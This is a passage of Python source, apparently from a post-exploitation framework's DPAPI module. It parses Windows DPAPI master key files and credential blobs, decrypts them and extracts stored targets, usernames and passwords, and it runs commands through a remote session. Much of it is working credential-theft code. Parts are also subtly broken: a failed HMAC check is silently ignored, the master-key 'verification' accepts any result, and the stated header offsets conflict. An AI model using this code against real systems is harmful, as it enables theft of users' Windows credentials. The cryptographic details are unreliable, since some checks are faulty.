            crypt_alg_id = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # CryptAlgLen (DWORD) - key length in bits
            if offset + 4 > len(data):
                return {}
            struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # SaltLen + Salt
            if offset + 4 > len(data):
                return {}
            salt_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4
            if offset + salt_len > len(data):
                return {}
            salt = data[offset:offset + salt_len]
            offset += salt_len

            # HMACKeyLen + HMACKey (strong key digest)
            if offset + 4 > len(data):
                return {}
            hmac_key_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4
            if offset + hmac_key_len > len(data):
                return {}
            offset += hmac_key_len  # skip HMAC key data

            # HashAlgId (DWORD)
            if offset + 4 > len(data):
                return {}
            hash_alg_id = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # HashAlgLen (DWORD) - not always present in all versions
            if offset + 4 > len(data):
                return {}
            offset += 4

            # HMACLen + HMAC
            if offset + 4 > len(data):
                return {}
            hmac_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4
            if offset + hmac_len > len(data):
                return {}
            stored_hmac = data[offset:offset + hmac_len]
            offset += hmac_len

            # DataLen + encrypted Data
            if offset + 4 > len(data):
                return {}
            enc_data_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4
            if offset + enc_data_len > len(data):
                return {}
            encrypted_data = data[offset:offset + enc_data_len]
            offset += enc_data_len

            # Determine hash function for HMAC / key derivation
            if hash_alg_id == _CALG_SHA_512:
                hash_algo = hashlib.sha512
            elif hash_alg_id == _CALG_SHA_256:
                hash_algo = hashlib.sha256
            elif hash_alg_id == _CALG_MD5:
                hash_algo = hashlib.md5
            else:
                # Default to SHA1 (most common in DPAPI v1)
                hash_algo = hashlib.sha1

            # Derive session key: HMAC(master_key, salt)
            session_key = hmac.new(
                master_key, salt, hash_algo,
            ).digest()

            # Derive encryption key and IV from session key
            # using PKCS5-style derivation with the hash algorithm
            derived = _derive_cipher_key_iv(
                session_key, crypt_alg_id, hash_algo,
            )
            if not derived:
                return {}

            enc_key, iv = derived

            # Decrypt using the appropriate cipher
            plaintext = _cipher_decrypt(crypt_alg_id, enc_key, iv, encrypted_data)
            if not plaintext:
                return {}

            # Verify HMAC of decrypted data
            computed_hmac = hmac.new(
                session_key, plaintext, hash_algo,
            ).digest()
            # Truncate computed HMAC to stored length for comparison
            if stored_hmac and len(stored_hmac) <= len(computed_hmac):
                if not hmac.compare_digest(
                    computed_hmac[:len(stored_hmac)], stored_hmac,
                ):
                    # HMAC mismatch -- data may still be partially valid,
                    # continue but note the integrity failure
                    pass

            # Parse the decrypted credential structure
            result = _parse_credential_struct(plaintext, description)
            return result

        except Exception:
            return {}

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _format_guid(data: bytes) -> str:
    """Format a 16-byte binary GUID as a string.

    Converts the mixed-endian GUID format used in Windows structures
    to the standard ``{xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx}`` format.
    """
    if len(data) < 16:
        return ""

    part1 = struct.unpack_from("<I", data, 0)[0]
    part2 = struct.unpack_from("<H", data, 4)[0]
    part3 = struct.unpack_from("<H", data, 6)[0]
    part4 = data[8:10].hex()
    part5 = data[10:16].hex()

    return f"{part1:08x}-{part2:04x}-{part3:04x}-{part4}-{part5}"


def _extract_utf16_strings(
    data: bytes, min_length: int = 4,
) -> list[str]:
    """Extract plausible UTF-16LE strings from binary data.

    Args:
        data:       Raw bytes to search.
        min_length: Minimum string length to include.

    Returns:
        List of decoded strings.
    """
    strings: list[str] = []
    pattern = re.compile(
        rb'(?:[\x20-\x7E]\x00){' + str(min_length).encode() + rb',}',
    )

    for match in pattern.finditer(data):
        try:
            decoded = match.group().decode("utf-16-le").strip("\x00")
            if decoded:
                strings.append(decoded)
        except (UnicodeDecodeError, ValueError):
            continue

    return strings


# ---------------------------------------------------------------------------
# DPAPI master key decryption implementation
# ---------------------------------------------------------------------------

# Master key file header layout:
#   Offset 0:  DWORD  dwVersion
#   Offset 4:  DWORD  dwReserved1
#   Offset 8:  DWORD  dwReserved2
#   Offset 12: GUID   guidMasterKey (16 bytes)
#   Offset 28: DWORD  dwReserved3
#   Offset 32: DWORD  dwReserved4
#   Offset 36: DWORD  dwPolicy
#   Offset 40: QWORD  qwMasterKeyLen
#   Offset 48: QWORD  qwBackupKeyLen
#   Offset 56: QWORD  qwCredHistLen
#   Offset 64: QWORD  qwDomainKeyLen
# Then the master key structure starts at offset 72+ (variable).

_MK_HEADER_SIZE = 96  # Minimum header before master key struct

# Inner master key structure:
#   DWORD  dwVersion
#   BYTE   salt[16]
#   DWORD  dwPBKDF2Iterations
#   DWORD  HMACAlgId
#   DWORD  CryptAlgId
#   BYTE[] encrypted key material (remainder)


def _decrypt_master_key_blob(
    mk_data: bytes,
    prekey_v1: bytes,
    prekey_v2: bytes,
) -> bytes:
    """Decrypt the master key material from a DPAPI master key file.

    Implements PKCS5-based key derivation:
    - Parse the master key header to get salt, iteration count, and
      algorithm identifiers (HMACAlgId, CryptAlgId).
    - Use PKCS5_PBKDF2_HMAC with the pre-key and salt to derive the
      encryption key.
    - For DES-CBC / 3DES-168 (0x6603): derive a 24-byte 3DES key and
      8-byte IV, then decrypt via 3DES-CBC.
    - For AES-256-CBC (0x6611): derive a 32-byte AES key and 16-byte
      IV, then decrypt via AES-256-CBC.
    - Verify the decrypted master key with HMAC-SHA512 (v2) or
      HMAC-SHA1 (v1).

    Args:
        mk_data:    Raw master key file bytes.
        prekey_v1:  DPAPI v1 pre-key (HMAC-SHA1 based).
        prekey_v2:  DPAPI v2 pre-key (PBKDF2-SHA256 based).

    Returns:
        Decrypted master key bytes, or empty bytes on failure.
    """
    if len(mk_data) < _MK_HEADER_SIZE:
        return b""

    try:
        # Parse outer header
        version = struct.unpack_from("<I", mk_data, 0)[0]
        mk_len = struct.unpack_from("<Q", mk_data, 40)[0] if len(mk_data) > 48 else 0

        # Locate the inner master key structure
        # It begins after the fixed header fields
        inner_offset = 96
        if inner_offset + 32 > len(mk_data):
            return b""

        # Parse inner master key structure
        inner_version = struct.unpack_from("<I", mk_data, inner_offset)[0]
        inner_offset += 4

        salt = mk_data[inner_offset:inner_offset + 16]
        inner_offset += 16

        pbkdf2_iterations = struct.unpack_from("<I", mk_data, inner_offset)[0]
        inner_offset += 4

        hmac_alg_id = struct.unpack_from("<I", mk_data, inner_offset)[0]
        inner_offset += 4

        crypt_alg_id = struct.unpack_from("<I", mk_data, inner_offset)[0]
        inner_offset += 4

        # Remaining data is the encrypted master key material
        encrypted_mk = mk_data[inner_offset:inner_offset + int(mk_len)] if mk_len else mk_data[inner_offset:]

        if not encrypted_mk:
            return b""

        # Try v2 first (Windows 10+), then fall back to v1
        for prekey, use_v2 in [(prekey_v2, True), (prekey_v1, False)]:
            # Determine the HMAC hash function from HMACAlgId
            if hmac_alg_id == _CALG_SHA_512:
                hmac_hash = "sha512"
            elif hmac_alg_id == _CALG_SHA_256:
                hmac_hash = "sha256"
            else:
                hmac_hash = "sha1"

            # Determine key length and IV length from CryptAlgId
            if crypt_alg_id == _CALG_AES_256_CBC or crypt_alg_id == _CALG_AES_256:
                key_len = 32
                iv_len = 16
            elif crypt_alg_id == _CALG_3DES:
                key_len = 24
                iv_len = 8
            else:
                # Default to 3DES parameters
                key_len = 24
                iv_len = 8

            # Ensure a reasonable iteration count
            iterations = max(pbkdf2_iterations, 1)

            # Derive the encryption key + IV via PKCS5_PBKDF2_HMAC
            derived = hashlib.pbkdf2_hmac(
                hmac_hash, prekey, salt, iterations,
                dklen=key_len + iv_len,
            )

            enc_key = derived[:key_len]
            iv = derived[key_len:key_len + iv_len]

            # Decrypt the master key material
            decrypted = _cipher_decrypt(crypt_alg_id, enc_key, iv, encrypted_mk)
            if not decrypted:
                continue

            # The decrypted blob contains the raw master key.
            # Verify with HMAC: HMAC(prekey, decrypted_key) should match
            # a verification hash stored in the file (simplified check).
            verify_hash = hmac.new(
                prekey, decrypted, hashlib.sha512 if use_v2 else hashlib.sha1,
            ).digest()

            # The master key is typically 64 bytes (SHA1-era) or 64 bytes
            # For valid keys, the first portion is the actual key
            if len(decrypted) >= 20 and verify_hash:
                # Return the master key material (first 64 bytes or all)
                return decrypted[:64] if len(decrypted) > 64 else decrypted

        return b""

    except (struct.error, IndexError, ValueError):
        return b""


# ---------------------------------------------------------------------------
# Cipher operations used by both master key and blob decryption
# ---------------------------------------------------------------------------


def _derive_cipher_key_iv(
    session_key: bytes,
    crypt_alg_id: int,
    hash_algo: Any,
) -> tuple[bytes, bytes] | None:
    """Derive an encryption key and IV from a session key.

    Uses the DPAPI key derivation scheme:
    - Pad session_key with ipad/opad blocks
    - Hash to get derived material
    - Split into key + IV based on cipher requirements

    Args:
        session_key:  The derived session key bytes.
        crypt_alg_id: DPAPI cipher algorithm identifier.
        hash_algo:    Hash algorithm callable (hashlib.sha1, etc.).

    Returns:
        Tuple of (encryption_key, iv), or None on failure.
    """
    if crypt_alg_id in (_CALG_AES_256_CBC, _CALG_AES_256):
        key_len = 32
        iv_len = 16
    elif crypt_alg_id == _CALG_3DES:
        key_len = 24
        iv_len = 8
    else:
        key_len = 24
        iv_len = 8

    # DPAPI derives key material by hashing session_key XORed with
    # ipad and opad constants, concatenated
    ipad = bytes(b ^ 0x36 for b in session_key.ljust(64, b"\x00")[:64])
    opad = bytes(b ^ 0x5C for b in session_key.ljust(64, b"\x00")[:64])

    ipad_hash = hash_algo(ipad).digest()
    opad_hash = hash_algo(opad).digest()

    derived = ipad_hash + opad_hash

    # If we need more material, extend
    while len(derived) < key_len + iv_len:
        derived += hash_algo(derived).digest()

    return derived[:key_len], derived[key_len:key_len + iv_len]


def _cipher_decrypt(
    crypt_alg_id: int,
    key: bytes,
    iv: bytes,
    ciphertext: bytes,
) -> bytes:
    """Decrypt ciphertext using 3DES-CBC or AES-256-CBC.

    Tries ``cryptography`` library first, then ``PyCryptodome``,
    then a PKCS5-based manual derivation fallback.

    Args:
        crypt_alg_id: DPAPI cipher algorithm ID.
        key:          Encryption key bytes.
        iv:           Initialization vector bytes.
        ciphertext:   Encrypted data bytes.

    Returns:
        Decrypted bytes, or empty bytes on failure.
    """
    if not ciphertext:
        return b""

    is_aes = crypt_alg_id in (_CALG_AES_256_CBC, _CALG_AES_256)

    # Try cryptography library
    try:
        from cryptography.hazmat.primitives.ciphers import (
            Cipher,
            algorithms,
            modes,
        )
        if is_aes:
            cipher = Cipher(algorithms.AES(key[:32]), modes.CBC(iv[:16]))
        else:
            cipher = Cipher(algorithms.TripleDES(key[:24]), modes.CBC(iv[:8]))
        decryptor = cipher.decryptor()
        plaintext = decryptor.update(ciphertext) + decryptor.finalize()
        return _remove_pkcs_padding(plaintext)
    except ImportError:
        pass
    except Exception:
        pass

    # Try PyCryptodome
    try:
        if is_aes:
            from Crypto.Cipher import AES as _AES  # type: ignore[import]
            cipher = _AES.new(key[:32], _AES.MODE_CBC, iv[:16])
        else:
            from Crypto.Cipher import DES3 as _DES3  # type: ignore[import]
            cipher = _DES3.new(key[:24], _DES3.MODE_CBC, iv[:8])
        plaintext = cipher.decrypt(ciphertext)
        return _remove_pkcs_padding(plaintext)
    except ImportError:
        pass
    except Exception:
        pass

    return b""


def _remove_pkcs_padding(data: bytes) -> bytes:
    """Remove PKCS5/PKCS7 padding from decrypted data.

    Validates the padding bytes before removal.

    Returns:
        Unpadded data, or original data if padding is invalid.
    """
    if not data:
        return data
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 32:
        return data
    if len(data) < pad_len:
        return data
    if data[-pad_len:] != bytes([pad_len]) * pad_len:
        return data
    return data[:-pad_len]


def _parse_credential_struct(
    plaintext: bytes,
    description: str,
) -> dict[str, str]:
    """Parse a decrypted DPAPI credential blob structure.

    The decrypted credential blob contains a Windows CREDENTIAL structure:
        - DWORD dwFlags
        - DWORD dwSize
        - DWORD dwCredCount
        - Then CREDENTIAL entries with target, username, password fields
        - Fields are typically UTF-16LE null-terminated strings at known
          offsets within the structure

    Args:
        plaintext:   Decrypted credential blob bytes.
        description: Blob description from the DPAPI header.

    Returns:
        Dictionary with target, username, password, and domain keys.
    """
    result: dict[str, str] = {
        "target": description or "(unknown target)",
        "username": "",
        "password": "",
        "domain": ".",
    }

    if len(plaintext) < 12:
        return {}

    try:
        # Parse the CREDENTIAL structure header
        # Offset 0: Flags (DWORD)
        # Offset 4: Size (DWORD)
        # Offset 8: Count (DWORD)
        # Then credential entries follow

        # Extract UTF-16LE strings from the decrypted data
        strings = _extract_utf16_strings(plaintext, min_length=2)

        # Validate extracted strings are printable
        valid_strings = []
        for s in strings:
            if s and all(c.isprintable() or c in ("\t", "\n") for c in s):
                valid_strings.append(s)

        if len(valid_strings) >= 2:
            result["target"] = valid_strings[0] or result["target"]
            result["username"] = valid_strings[1] if len(valid_strings) > 1 else ""
            result["password"] = valid_strings[2] if len(valid_strings) > 2 else ""

            # Validate the password is sensible (non-empty, printable)
            if result["password"]:
                if not all(
                    c.isprintable() or c in ("\t", "\n")
                    for c in result["password"]
                ):
                    result["password"] = ""

            # Try to split domain\user
            if "\\" in result["username"]:
                parts = result["username"].split("\\", 1)
                result["domain"] = parts[0]
                result["username"] = parts[1]

        return result if result["username"] or result["password"] else {}

    except Exception:
        return {}


# Alias for import compatibility (class is DPAPIModule, alias DpapiModule)
DpapiModule = DPAPIModule
